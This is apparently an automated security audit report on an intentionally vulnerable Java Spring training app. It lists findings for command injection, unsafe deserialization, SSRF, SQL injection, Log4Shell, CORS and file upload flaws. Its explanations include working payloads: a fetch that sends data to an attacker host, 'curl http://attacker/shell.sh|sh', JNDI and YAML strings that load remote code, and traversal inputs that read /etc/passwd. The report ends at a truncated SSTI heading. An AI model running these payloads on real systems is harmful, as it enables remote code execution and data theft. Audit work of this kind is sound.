
## src/main/java/org/joychou/RMI/Server.java

### [MEDIUM] Unauthenticated RMI service exposed on all network interfaces
- **File**: `src/main/java/org/joychou/RMI/Server.java:19-22`
- **CWE**: CWE-306
- **Evidence**:
```java
Hello stub = (Hello) UnicastRemoteObject.exportObject(obj, 0);
LocateRegistry.createRegistry(1099);
Registry registry = LocateRegistry.getRegistry();
registry.bind("Hello", stub);
```
- **Explanation**: The RMI registry is created on port 1099 and the remote object is exported with no `RMIClientSocketFactory`/`RMIServerSocketFactory`, no TLS, and no authentication mechanism. The registry and the exported object bind to all local interfaces (0.0.0.0), so any host that can reach the server can connect, enumerate the bound names (`list()`), and invoke the exposed remote methods. RMI provides no built-in caller authentication, so access control must be enforced externally (firewall/socket factory), which is absent here. An attacker gains an unauthenticated network entry point into the JVM, which is the standard foothold for further RMI attacks (e.g., deserialization attacks against the RMI endpoint).

### [MEDIUM] Insecure deserialization attack surface via raw RMI endpoint
- **File**: `src/main/java/org/joychou/RMI/Server.java:19-20`
- **CWE**: CWE-502
- **Evidence**:
```java
Hello stub = (Hello) UnicastRemoteObject.exportObject(obj, 0);
LocateRegistry.createRegistry(1099);
```
- **Explanation**: The RMI transport natively deserializes attacker-controlled Java objects during protocol communication (registry calls and the Distributed Garbage Collector layer reachable through the exported object's port). The object is exported without any deserialization `ObjectInputFilter` (no JEP 290 filter is supplied to `exportObject`, and no `jdk.serialFilter` is set in the code). On JDK builds without the built-in RMI registry/DGC whitelist filters (pre 8u121 / 8u221), or whenever gadget-chain classes are present on the server classpath, an attacker with network access to port 1099 can send malicious serialized payloads (e.g., ysoserial JRMP/JRMPClient-style attacks) to achieve remote code execution in this JVM. Mitigations would include supplying a strict deserialization filter, restricting network access to the RMI ports, and avoiding raw RMI exposure.

## src/main/java/org/joychou/controller/CommandInject.java

### [CRITICAL] OS Command Injection via `filepath` request parameter
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:27`
- **CWE**: CWE-78
- **Evidence**:
```java
@GetMapping("/codeinject")
public String codeInject(String filepath) throws IOException {

    String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
    ProcessBuilder builder = new ProcessBuilder(cmdList);
```
- **Explanation**: The unvalidated, attacker-controlled `filepath` query parameter is concatenated into a command string that is executed by `sh -c`. Because `sh -c` interprets shell metacharacters, an attacker can chain arbitrary commands, e.g. `GET /codeinject?filepath=/tmp;cat /etc/passwd` or `filepath=/tmp$(whoami)` / `` /tmp`id` ``. The command output is returned directly in the HTTP response, giving the attacker full remote code execution on the server (and revealing results), with the privileges of the application process.

### [CRITICAL] OS Command Injection via `Host` request header
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:44`
- **CWE**: CWE-78
- **Evidence**:
```java
String host = request.getHeader("host");
logger.info(host);
String[] cmdList = new String[]{"sh", "-c", "curl " + host};
ProcessBuilder builder = new ProcessBuilder(cmdList);
```
- **Explanation**: The attacker-controlled HTTP `Host` header is concatenated unsanitized into a command string executed by `sh -c`. Since the `Host` header is fully user-supplied on any HTTP client (curl, netcat, custom scripts), an attacker can send `Host: hacked by joychou;cat /etc/passwd` (or use `|`, `$(...)`, backticks) to `GET /codeinject/host` and execute arbitrary operating-system commands on the server. The command output is echoed back in the response, confirming exploitation and enabling direct exfiltration.

## src/main/java/org/joychou/controller/Cors.java

### [HIGH] Reflected arbitrary Origin in CORS with credentials enabled
- **File**: `src/main/java/org/joychou/controller/Cors.java:27`
- **CWE**: CWE-942
- **Evidence**:
```
String origin = request.getHeader("origin");
response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
```
- **Explanation**: The endpoint copies the attacker-controlled `Origin` request header verbatim into `Access-Control-Allow-Origin` and simultaneously enables `Access-Control-Allow-Credentials: true`. This authorizes *any* origin to make credentialed cross-origin reads. An attacker hosts a page at, e.g., `http://evil.com` containing:
```js
fetch("https://target/cors/vuln/origin", { credentials: "include" })
  .then(r => r.text())
  .then(d => fetch("http://attacker/collect?d=" + encodeURIComponent(d)));
```
When an authenticated victim visits the attacker's page, the browser sends the victim's session cookie, and because the server reflects `Access-Control-Allow-Origin: http://evil.com` with credentials allowed, the attacker's JavaScript can read the full response body, bypassing the same-origin policy. Any session-bound data served by this endpoint (e.g., user info as done in `/cors/sec/checkOrigin` in the same class) can be exfiltrated to the attacker.

### [LOW] Wildcard CORS exposes response body to any origin
- **File**: `src/main/java/org/joychou/controller/Cors.java:36`
- **CWE**: CWE-942
- **Evidence**:
```
response.setHeader("Access-Control-Allow-Origin", "*");
```
- **Explanation**: Setting `Access-Control-Allow-Origin: *` allows any website to read this endpoint's response cross-origin via `fetch`/XHR, disclosing the PII returned in `info` (name and phone number) to arbitrary third-party pages. Impact is limited because credentials are not permitted with the `*` wildcard (browsers reject the combination with `credentials: "include"`), so cookie-authenticated per-user data is not exposed — only the static response body.

## src/main/java/org/joychou/controller/Deserialize.java

### [CRITICAL] Insecure Java native deserialization of attacker-controlled cookie (RCE)
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:50`
- **CWE**: CWE-502
- **Evidence**:
```java
String rememberMe = cookie.getValue();
byte[] decoded = Base64.getDecoder().decode(rememberMe);

ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
ObjectInputStream in = new ObjectInputStream(bytes);
in.readObject();
```
- **Explanation**: The `rememberMe` cookie is fully attacker-controlled and is Base64-decoded then passed directly to `ObjectInputStream.readObject()` with no class filtering at all. Any attacker with access to the endpoint can send a Base64-encoded serialized gadget chain (e.g., `ysoserial CommonsCollections5`, as the code comment itself demonstrates) and achieve remote code execution on the server during `readObject()`, since the application deserializes untrusted data while vulnerable gadget libraries are on the classpath.

### [CRITICAL] Jackson polymorphic deserialization with default typing enables RCE
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:91`
- **CWE**: CWE-502
- **Evidence**:
```java
public void Jackson(String payload) {
    ObjectMapper mapper = new ObjectMapper();
    mapper.enableDefaultTyping();
    try {
        Object obj = mapper.readValue(payload, Object.class);
```
- **Explanation**: The `payload` request parameter is deserialized by Jackson with `enableDefaultTyping()`, which allows the JSON to specify an arbitrary class to instantiate in the form `["fully.qualified.ClassName", {...}]`. With gadget classes available on the classpath, an attacker achieves remote code execution — e.g., JNDI injection via classes such as `com.sun.rowset.JdbcRowSetImpl` or the `org.jsecurity.realm.jndi.JndiRealmFactory` payload that is even left commented out at line 87, triggering a connection to an attacker-controlled LDAP/RMI server and resulting in RCE. The input is never validated or restricted to expected types.

### [MEDIUM] Deserialization filter relies on a class blacklist
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:76`
- **CWE**: CWE-184
- **Evidence**:
```java
AntObjectInputStream in = new AntObjectInputStream(bytes);  // throw InvalidClassException
in.readObject();
```
- **Explanation**: The endpoint still deserializes untrusted, attacker-supplied cookie data, protecting it only with a blacklist of known-bad classes (`AntObjectInputStream`). Blacklist-based deserialization filters are a concrete security weakness: they are inherently incomplete and bypassable with any gadget class not present in the list (new gadget chains are discovered regularly), unlike an allowlist of expected types. An attacker who knows or guesses a gadget class absent from the blacklist achieves the same RCE as the unfiltered endpoint.

## src/main/java/org/joychou/controller/Fastjson.java

### [CRITICAL] Fastjson deserialization of untrusted user input leading to RCE
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:23`
- **CWE**: CWE-502
- **Evidence**:
```java
public String Deserialize(@RequestBody String params) {
    ...
    JSONObject ob = JSON.parseObject(params);
```
- **Explanation**: The raw, attacker-controlled POST body is passed directly to fastjson's `JSON.parseObject()` with no type restriction, allow-list, or safe-mode configuration. Fastjson's auto-type feature lets an attacker specify arbitrary classes via the `@type` JSON key, and the object's setters/getters are invoked during parsing. On vulnerable fastjson versions (≤ 1.2.24, plus known auto-type bypasses in later versions such as ≤ 1.2.47/1.2.68 depending on configuration), this enables well-known gadget chains without needing `Feature.SupportNonPublicField` — e.g., `{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://attacker.com/Exploit","autoCommit":true}` triggers a JNDI lookup to an attacker-controlled LDAP/RMI server, loading and executing attacker-supplied code. The impact is unauthenticated remote code execution on the application server. The developer's own `main` method (lines 30–33) demonstrates exactly this class of exploit using a `TemplatesImpl` bytecode payload, confirming the codebase is exposed to fastjson RCE gadgets.

### [LOW] Internal exception details disclosed to the client
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:26`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (Exception e) {
    return e.toString();
}
```
- **Explanation**: Any exception raised while parsing the attacker-supplied JSON (including fastjson auto-type/deny messages) is returned verbatim in the HTTP response. This leaks internal class names, library versions, and filter/blacklist details, which helps an attacker fingerprint the exact fastjson version and tailor a working deserialization exploit against the CRITICAL vulnerability above.

## src/main/java/org/joychou/controller/FileUpload.java

### [CRITICAL] Arbitrary file write via path traversal in unrestricted upload endpoint
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:62`
- **CWE**: CWE-22
- **Evidence**:
```
byte[] bytes = file.getBytes();
Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: The `POST /file/upload` endpoint performs no validation whatsoever on the uploaded file, and the destination path is built by concatenating the client-supplied `file.getOriginalFilename()` directly onto `/tmp/`. An attacker crafting a multipart request with a filename such as `../../webapps/ROOT/shell.jsp` or `../../etc/cron.d/pwn` escapes the upload directory and writes arbitrary content to any location writable by the application user. Because the file content is also fully attacker-controlled (no suffix, MIME, or content checks on this endpoint), this is an arbitrary file write that can be escalated to remote code execution (e.g., dropping a JSP webshell into the servlet container's web root, overwriting application configuration, or planting cron/SSH files), or denial of service by overwriting critical files.

### [MEDIUM] Path traversal in "picture-only" upload endpoint (arbitrary write/deletion restricted to image extensions)
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:144`
- **CWE**: CWE-22
- **Evidence**:
```
String filePath = UPLOADED_FOLDER + fileName;
...
Path path = Paths.get(UPLOADED_FOLDER + multifile.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: Although the endpoint validates the file suffix, MIME type, and image content, the filename itself is never sanitized. A filename such as `../../var/www/html/avatars/../../etc/../../home/user/evil.jpg` still passes the suffix whitelist (the substring after the last `.` is `.jpg`) and the `ImageIO.read` content check, while `Paths.get("/tmp/" + name)` resolves outside `/tmp/`. An attacker can therefore create or overwrite any file whose name ends in an image extension at an arbitrary filesystem location, e.g., replacing trusted static images served by the application (content-spoofing/phishing) or corrupting files. Additionally, on validation failure the handler calls `deleteFile(filePath)` (lines 107, 125, 136) with the same unsanitized path, giving the attacker a primitive to delete arbitrary files ending in an image suffix (e.g., `../../opt/app/config.png`).

### [LOW] Unvalidated file content persisted to disk with attacker-controlled extension before validation, with incomplete cleanup
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:93`
- **CWE**: CWE-434
- **Evidence**:
```
File excelFile = convert(multifile);
```
```
randomFilePath = UPLOADED_FOLDER + uuid + suffix;
File convFile = new File(randomFilePath);
...
fos.write(multiFile.getBytes());
```
- **Explanation**: `convert()` is invoked at line 93 *before* the suffix whitelist, MIME blacklist, and image-content checks, and it writes the full attacker-supplied content to `/tmp/<uuid><suffix>` where `suffix` is taken from the raw client filename. If the upload fails validation (e.g., a `shell.jsp` or `shell.html` payload), the method returns at line 108 after calling `deleteFile(filePath)` — which deletes the wrong path (`/tmp/<originalName>`, a file that was never written) — so the temp file `/tmp/<uuid>.jsp` containing arbitrary attacker content remains on disk. Combined with any other weakness that exposes or executes files from that location (e.g., a local file inclusion, a serving misconfiguration, or a backup/archiving job), this leaves attacker-controlled executable content persistently on the host. The cleanup logic also uses a mutable `static` field for `randomFilePath`, so under concurrent requests one request can delete another request's temp file, further defeating cleanup.

## src/main/java/org/joychou/controller/Jwt.java

### [LOW] Authentication JWT cookie lacks HttpOnly flag
- **File**: `src/main/java/org/joychou/controller/Jwt.java`:40
- **CWE**: CWE-1004
- **Evidence**:
```
        String token = JwtUtils.generateTokenByJavaJwt(loginUser);
        Cookie cookie = new Cookie(COOKIE_NAME, token);

        cookie.setMaxAge(86400);    // 1 DAY
        cookie.setPath("/");
        cookie.setSecure(true);
        response.addCookie(cookie);
```
- **Explanation**: The cookie set on line 40 stores the JWT bearer token that authenticates the user, but it is configured with `setSecure(true)` only — `cookie.setHttpOnly(true)` is never called. The token is therefore readable by any client-side JavaScript via `document.cookie`. Any XSS flaw (reflected, stored, or DOM-based) elsewhere in the application lets an attacker exfiltrate the JWT and hijack the victim's session for up to 1 day (MaxAge 86400, line 42), since the token is a self-contained bearer credential. Marking the cookie HttpOnly blocks JavaScript access and mitigates token theft via XSS.

## src/main/java/org/joychou/controller/Log4j.java

### [CRITICAL] Log4Shell – JNDI Injection leading to Remote Code Execution (CVE-2021-44228)
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-917
- **Evidence**:
```java
@RequestMapping(value = "/log4j")
public String log4j(String token) {
    logger.error(token);
    return token;
}
```
- **Explanation**: The attacker-controlled `token` request parameter is passed directly into the Log4j 2 logger without any sanitization. When a vulnerable Log4j 2 version (2.0-beta9 through 2.14.1, before the 2.15.0 fix) is on the classpath, the message lookup mechanism resolves `${...}` expressions in logged strings. An attacker sends a request such as `GET /log4j?token=${jndi:ldap://attacker.com/Exploit}`; Log4j performs the JNDI lookup, fetches a malicious LDAP/RMI reference from the attacker-controlled server, loads the returned Java class, and executes its constructor/static initializer — resulting in unauthenticated Remote Code Execution on the application server. The code's own comment (`http://localhost:8080/log4j?token=${jndi:ldap://127.0.0.1:1389/0iun75}` and "Fix: Update log4j to lastet version") confirms the dependency is a vulnerable Log4j version. Impact is full server compromise. Remediation: upgrade Log4j to ≥ 2.17.1 (or apply vendor mitigation, e.g., set `log4j2.formatMsgNoLookups=true` / remove the JndiLookup class) and avoid logging raw user input.

## src/main/java/org/joychou/controller/PathTraversal.java

### [HIGH] Unauthenticated arbitrary file read via path traversal
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:25`
- **CWE**: CWE-22
- **Evidence**:
```java
@GetMapping("/path_traversal/vul")
public String getImage(String filepath) throws IOException {
    return getImgBase64(filepath);
}
...
private String getImgBase64(String imgFile) throws IOException {
    ...
    File f = new File(imgFile);
    if (f.exists() && !f.isDirectory()) {
        byte[] data = Files.readAllBytes(Paths.get(imgFile));
        return new String(Base64.encodeBase64(data));
```
- **Explanation**: The `filepath` request parameter is passed directly, without any validation or canonicalization, to `Files.readAllBytes(Paths.get(imgFile))`. An attacker can supply relative traversal sequences or absolute paths, e.g. `GET /path_traversal/vul?filepath=../../../../../etc/passwd` (as the in-code comment itself demonstrates) or `filepath=/etc/shadow` / `filepath=C:\Windows\win.ini`, since `new File(imgFile)` accepts absolute paths. The file's contents are returned base64-encoded in the HTTP response, giving an unauthenticated attacker arbitrary file read with the privileges of the application process. This allows exfiltration of configuration files, hardcoded credentials, private keys, and source code, and can escalate to full compromise (e.g., retrieving SSH keys or database credentials). The `/path_traversal/sec` endpoint applies `SecurityUtil.pathFilter`, but the `/vul` endpoint has no such control.

## src/main/java/org/joychou/controller/QLExpress.java

### [CRITICAL] QLExpress Expression Language Injection leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:26`
- **CWE**: CWE-917
- **Evidence**:
```java
public String vuln1(HttpServletRequest req) throws Exception{
    String express = WebUtils.getRequestBody(req);
    System.out.println(express);
    ExpressRunner runner = new ExpressRunner();
    DefaultContext<String, Object> context = new DefaultContext<String, Object>();
    Object r = runner.execute(express, context, null, true, false);
```
- **Explanation**: The raw HTTP request body is passed unmodified into the QLExpress expression engine (`runner.execute(...)`). QLExpress is a full-featured script/expression language that supports constructing arbitrary Java objects and invoking arbitrary methods, and no sandboxing is applied here (unlike the `/sec` endpoint, which calls `QLExpressRunStrategy.setForbidInvokeSecurityRiskMethods(true)` and whitelists methods). An unauthenticated attacker can POST a payload such as the one documented in the file's own comment:
```
url = 'http://attacker.com:8888/';
classLoader = new java.net.URLClassLoader([new java.net.URL(url)]);
classLoader.loadClass('Hello').newInstance();
```
or directly `Runtime.getRuntime().exec("...")`, causing the server to load and instantiate attacker-controlled classes or execute arbitrary OS commands with the privileges of the application process. Impact is complete server compromise (RCE).

Note: the `/sec` endpoint applies the vendor-recommended QLExpress sandbox (method whitelist), so it is not flagged here; `/vuln1` performs the identical evaluation with no restrictions.

## src/main/java/org/joychou/controller/Rce.java

### [CRITICAL] OS Command Injection via `Runtime.exec` on user-supplied `cmd` parameter
- **File**: `src/main/java/org/joychou/controller/Rce.java:36`
- **CWE**: CWE-78
- **Evidence**:
```java
@GetMapping("/runtime/exec")
public String CommandExec(String cmd) {
    Runtime run = Runtime.getRuntime();
    ...
    Process p = run.exec(cmd);
```
- **Explanation**: The `cmd` request parameter is bound directly by Spring and passed unvalidated/unescaped to `Runtime.exec()`. An attacker sends `GET /rce/runtime/exec?cmd=id` (or any command, e.g. `cmd=curl http://attacker/shell.sh|sh`) and the command is executed with the privileges of the application server. The command output is even returned in the HTTP response, giving the attacker full interactive command execution and access to application secrets, files, and the host.

### [CRITICAL] OS Command Injection via `ProcessBuilder` with `/bin/sh -c`
- **File**: `src/main/java/org/joychou/controller/Rce.java:68`
- **CWE**: CWE-78
- **Evidence**:
```java
String[] arrCmd = {"/bin/sh", "-c", cmd};
ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
Process p = processBuilder.start();
```
- **Explanation**: The user-controlled `cmd` parameter is executed through `/bin/sh -c`, so shell metacharacters are fully interpreted. A request such as `GET /rce/ProcessBuilder?cmd=cat%20/etc/passwd` or `cmd=whoami` runs arbitrary commands on the server as the JVM user, resulting in complete system compromise. The command output is returned to the attacker in the response body.

### [CRITICAL] Remote Code Execution via Nashorn `load()` of attacker-controlled URL
- **File**: `src/main/java/org/joychou/controller/Rce.java:99`
- **CWE**: CWE-94
- **Evidence**:
```java
String cmd = String.format("load(\"%s\")", jsurl);
engine.eval(cmd, bindings);
```
- **Explanation**: The `jsurl` query parameter is interpolated into a `load("<url>")` script that is evaluated by the Nashorn JS engine, which fetches and executes attacker-supplied JavaScript from an arbitrary remote server. As the Javadoc comment itself demonstrates, the loaded script can call `java.lang.Runtime.getRuntime().exec(...)` to run arbitrary OS commands. An attacker hosts a malicious `.js` file and sends `GET /rce/jscmd?jsurl=http://attacker.com/evil.js`, achieving unauthenticated remote code execution. (The string interpolation also trivially breaks out of the quotes, e.g. `jsurl=x")...eval(...//`.)

### [CRITICAL] Unsafe SnakeYAML deserialization allowing arbitrary code execution
- **File**: `src/main/java/org/joychou/controller/Rce.java:113`
- **CWE**: CWE-502
- **Evidence**:
```java
Yaml y = new Yaml();
y.load(content);
```
- **Explanation**: `new Yaml()` without `SafeConstructor` allows instantiation of arbitrary Java classes via YAML tags. An attacker sends `GET /rce/vuln/yarm?content=!!javax.script.ScriptEngineManager%20[!!java.net.URLClassLoader%20[[!!java.net.URL%20[%22http://attacker.com/yaml-payload.jar%22]]]]`, causing the server to load a remote JAR and invoke its constructors/static initializers — a well-known gadget (e.g. artsploit/yaml-payload) yielding full remote code execution. Note the sibling `/sec/yarm` endpoint using `new Yaml(new SafeConstructor())` is the correct mitigation, confirming this one is intentionally unsafe.

### [CRITICAL] Arbitrary Groovy script execution (Eval Injection)
- **File**: `src/main/java/org/joychou/controller/Rce.java:129`
- **CWE**: CWE-95
- **Evidence**:
```java
GroovyShell groovyShell = new GroovyShell();
groovyShell.evaluate(content);
```
- **Explanation**: The `content` request parameter is passed directly to `GroovyShell.evaluate()`, which compiles and executes it as a Groovy script with full access to the Java runtime. A request such as `GET /rce/groovy?content="id".execute().text` (or `"open -a Calculator".execute()` as noted in the code comment) executes arbitrary OS commands or arbitrary Java/Groovy code as the application user, resulting in unauthenticated remote code execution.

## src/main/java/org/joychou/controller/SQLI.java

### [HIGH] SQL Injection in JDBC query via string concatenation
- **File**: `src/main/java/org/joychou/controller/SQLI.java:65`
- **CWE**: CWE-89
- **Evidence**:
```
            // sqli vuln code
            Statement statement = con.createStatement();
            String sql = "select * from users where username = '" + username + "'";
            logger.info(sql);
            ResultSet rs = statement.executeQuery(sql);
```
- **Explanation**: The unauthenticated endpoint `/sqli/jdbc/vuln` concatenates the attacker-controlled `username` request parameter directly into the SQL text and executes it with `Statement`. An attacker can send `?username=' OR '1'='1` to bypass the WHERE clause, or use `UNION SELECT` payloads to read arbitrary tables. Since the endpoint returns the query result (including the `password` column) in the HTTP response, an attacker can dump the `users` table and any other data the DB account can read, and potentially modify/delete data depending on DB privileges.

### [HIGH] SQL Injection despite PreparedStatement (input concatenated before prepare)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:149`
- **CWE**: CWE-89
- **Evidence**:
```
            String sql = "select * from users where username = '" + username + "'";
            PreparedStatement st = con.prepareStatement(sql);
```
- **Explanation**: `PreparedStatement` only protects values bound via `?` placeholders. Here the user-controlled `username` parameter is concatenated into the SQL string *before* `prepareStatement()` is called, so the statement is fully injectable exactly like the plain `Statement` version. A request such as `/sqli/jdbc/ps/vuln?username=joychou' or 'a'='a` returns all rows, and `UNION`-based payloads allow arbitrary data extraction from the database.

### [HIGH] MyBatis SQL injection via raw parameter interpolation (vuln01)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:183`
- **CWE**: CWE-89
- **Evidence**:
```
    @GetMapping("/mybatis/vuln01")
    public List<User> mybatisVuln01(@RequestParam("username") String username) {
        return userMapper.findByUserNameVuln01(username);
    }
```
- **Explanation**: The raw request parameter is passed to a mapper that interpolates it into the SQL text (the documented generated query is `select * from users where username = 'joychou' or '1'='1'`, i.e. `${username}` in the mapper instead of a `#{}` bind placeholder). An unauthenticated attacker sends `?username=' or '1'='1` to retrieve every user row — the `User` entity returned includes the password field — or uses `UNION SELECT` payloads to exfiltrate arbitrary tables.

### [HIGH] MyBatis SQL injection in LIKE clause (vuln02)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:193`
- **CWE**: CWE-89
- **Evidence**:
```
    @GetMapping("/mybatis/vuln02")
    public List<User> mybatisVuln02(@RequestParam("username") String username) {
        return userMapper.findByUserNameVuln02(username);
    }
```
- **Explanation**: The parameter is interpolated into the SQL text of a LIKE clause (documented as `select * from users where username like '%joychou' or '1'='1%'`, i.e. `${}` interpolation). The injected value can terminate the string and append arbitrary boolean/UNION conditions, e.g. `?username=%' or 1=1 -- `, returning all users (including password hashes) and enabling extraction of any data in the database.

### [HIGH] ORDER BY SQL injection via unvalidated sort parameter (vuln03)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:203`
- **CWE**: CWE-89
- **Evidence**:
```
    @GetMapping("/mybatis/orderby/vuln03")
    public List<User> mybatisVuln03(@RequestParam("sort") String sort) {
        return userMapper.findByUserNameVuln03(sort);
    }
```
- **Explanation**: The raw `sort` parameter is interpolated after `ORDER BY` (documented as `select * from users order by id desc-- asc`). Since ORDER BY cannot use bind placeholders, the value must be whitelisted; here an attacker controls arbitrary SQL appended to the query, e.g. `?sort=id desc--`, or blind-injection payloads such as error-based (`extractvalue`/`updatexml`) or boolean-based subqueries, to exfiltrate the entire database contents even though results are only reflected as row order.

### [LOW] SQL injection defense relies on a keyword blacklist filter
- **File**: `src/main/java/org/joychou/controller/SQLI.java:242`
- **CWE**: CWE-184
- **Evidence**:
```
    @GetMapping("/mybatis/orderby/sec04")
    public List<User> mybatisOrderBySec04(@RequestParam("sort") String sort) {
        return userMapper.findByUserNameVuln03(SecurityUtil.sqlFilter(sort));
    }
```
- **Explanation**: The same injectable ORDER BY sink as vuln03 is "fixed" only by applying `SecurityUtil.sqlFilter`, a blacklist-based input filter. Blacklist filtering for SQL injection is an incomplete control (CWE-184): keywords/functions not present in the list (e.g., `extractvalue`, `updatexml`, `into outfile`), comment tricks, or encoding variations typically bypass it, restoring the injection. The correct fix is a strict whitelist of allowed column names and sort directions, not a denylist.

## src/main/java/org/joychou/controller/SSRF.java

### [CRITICAL] SSRF with arbitrary local file read via URLConnection
- **File**: `src/main/java/org/joychou/controller/SSRF.java:44-47`
- **CWE**: CWE-918
- **Evidence**:
```
@RequestMapping(value = "/urlConnection/vuln", method = {RequestMethod.POST, RequestMethod.GET})
public String URLConnectionVuln(String url) {
    return HttpUtils.URLConnection(url);
}
```
- **Explanation**: The attacker fully controls the `url` parameter, which is passed to `HttpUtils.URLConnection()` with no scheme, host, or IP validation. As documented in the method's own Javadoc, the underlying `URLConnection` supports `file`, `ftp`, `jar`, `netdoc` in addition to `http/https`, and follows redirects by default. Exploitation: `GET /ssrf/urlConnection/vuln?url=file:///etc/passwd` reads arbitrary local files, `?url=http://169.254.169.254/latest/meta-data/` steals cloud instance credentials, and `?url=http://internal-host:port/` probes and interacts with internal services. The response body is returned to the attacker, making this a full-read SSRF.

### [CRITICAL] SSRF with arbitrary local file read via URL.openStream()
- **File**: `src/main/java/org/joychou/controller/SSRF.java:118-130`
- **CWE**: CWE-918
- **Evidence**:
```
URL u = new URL(url);
int length;
byte[] bytes = new byte[1024];
inputStream = u.openStream(); // send request
outputStream = response.getOutputStream();
```
- **Explanation**: The user-supplied `url` is converted to a `java.net.URL` and fetched via `openStream()` with zero validation. Because the stream is piped directly into the HTTP response, an attacker gets the full content back. Exploitation: `GET /ssrf/openStream?url=file:///etc/passwd` exfiltrates local files (the Javadoc itself documents this), `?url=file:///C:/Windows/win.ini` on Windows, or `?url=http://169.254.169.254/...` to retrieve cloud metadata tokens. No scheme allowlist, no internal-IP blacklist, no SSRF hook is applied.

### [HIGH] SSRF via HttpURLConnection with user-controlled URL
- **File**: `src/main/java/org/joychou/controller/SSRF.java:87-90`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/HttpURLConnection/vuln")
public String httpURLConnectionVuln(@RequestParam String url) {
    return HttpUtils.HttpURLConnection(url);
}
```
- **Explanation**: The `url` request parameter is fetched server-side without any validation and without the SSRF hook used by the sibling `/sec` endpoint. An attacker can make the server issue arbitrary GET requests to internal-only services (e.g., `http://127.0.0.1:8080/actuator/env`, admin panels, databases with HTTP interfaces) or cloud metadata endpoints; since redirects are followed by default, even a redirect-based filter could be bypassed. The response body is returned to the attacker, enabling data exfiltration from the internal network.

### [HIGH] SSRF via HttpAsyncClients with user-controlled URL
- **File**: `src/main/java/org/joychou/controller/SSRF.java:265-268`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/HttpSyncClients/vuln")
public String HttpSyncClients(@RequestParam("url") String url) {
    return HttpUtils.HttpAsyncClients(url);
}
```
- **Explanation**: The attacker-controlled `url` is passed directly to the Apache HttpAsyncClient request with no scheme/host validation and no SSRF hook. An attacker can scan and access the internal network from the server's position (internal host discovery, hitting unexposed services, cloud metadata at `169.254.169.254`) and read the response, turning the application into a proxy into the internal network.

### [HIGH] SSRF via RestTemplate following redirects
- **File**: `src/main/java/org/joychou/controller/SSRF.java:285-290`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/restTemplate/vuln2")
public String RestTemplateUrl(String url){
    HttpHeaders headers = new HttpHeaders();
    headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
    return httpService.RequestHttp(url, headers);
}
```
- **Explanation**: The user-supplied `url` is fetched with `httpService.RequestHttp()`, which (unlike the `vuln1` variant) follows redirects and performs no URL validation shown. An attacker can directly request internal resources, or host an external page that 302-redirects to an internal/metadata address, defeating any redirect-agnostic checks. The response is returned to the attacker, allowing exfiltration of internal service output.

### [HIGH] SSRF via RestTemplate without internal-IP validation
- **File**: `src/main/java/org/joychou/controller/SSRF.java:277-282`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/restTemplate/vuln1")
public String RestTemplateUrlBanRedirects(String url){
    HttpHeaders headers = new HttpHeaders();
    headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
    return httpService.RequestHttpBanRedirects(url, headers);
}
```
- **Explanation**: Although redirects are banned, the attacker still fully controls the target URL and no internal-IP/DNS-based filtering is applied. An attacker can directly request `http://169.254.169.254/latest/meta-data/`, `http://127.0.0.1:...`, or internal RFC1918 addresses and read the responses. Banning redirects alone does not mitigate SSRF when the initial URL is attacker-chosen.

### [HIGH] SSRF via Hutool HttpUtil with user-controlled URL
- **File**: `src/main/java/org/joychou/controller/SSRF.java:298-301`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/hutool/vuln")
public String hutoolHttp(String url){
    return HttpUtil.get(url);
}
```
- **Explanation**: The raw `url` parameter is passed to `HttpUtil.get()` with no validation and no SSRF hook. An attacker can force the server to issue GET requests to any internal or external target and receives the response body, enabling internal service enumeration, interaction with unauthenticated internal APIs, and retrieval of cloud provider metadata credentials.

### [HIGH] DNS rebinding bypasses SSRF check (TOCTOU on DNS resolution)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:308-315`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/dnsrebind/vuln")
public String DnsRebind(String url) {
    java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
    if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
        return "Dangerous url";
    }
    return HttpUtil.get(url);
}
```
- **Explanation**: The SSRF check (`checkSSRFWithoutRedirect`) resolves the hostname and validates the IP at check time, but `HttpUtil.get(url)` performs a second, independent DNS resolution at request time. The code explicitly disables DNS caching (`negative.ttl = 0`, per the Javadoc "DnsRebind SSRF in java by setting ttl is zero"), so nothing pins the first resolution. An attacker controlling an authoritative DNS server can answer the first lookup with a safe public IP (passing the check) and the second lookup with an internal IP (e.g., `127.0.0.1`, `169.254.169.254`), achieving full SSRF into the internal network despite the validation.

## src/main/java/org/joychou/controller/SSTI.java

### [CRITICAL] Server-Side Template Injection (SSTI) leading to Remote Code Execution in Velocity template evaluation
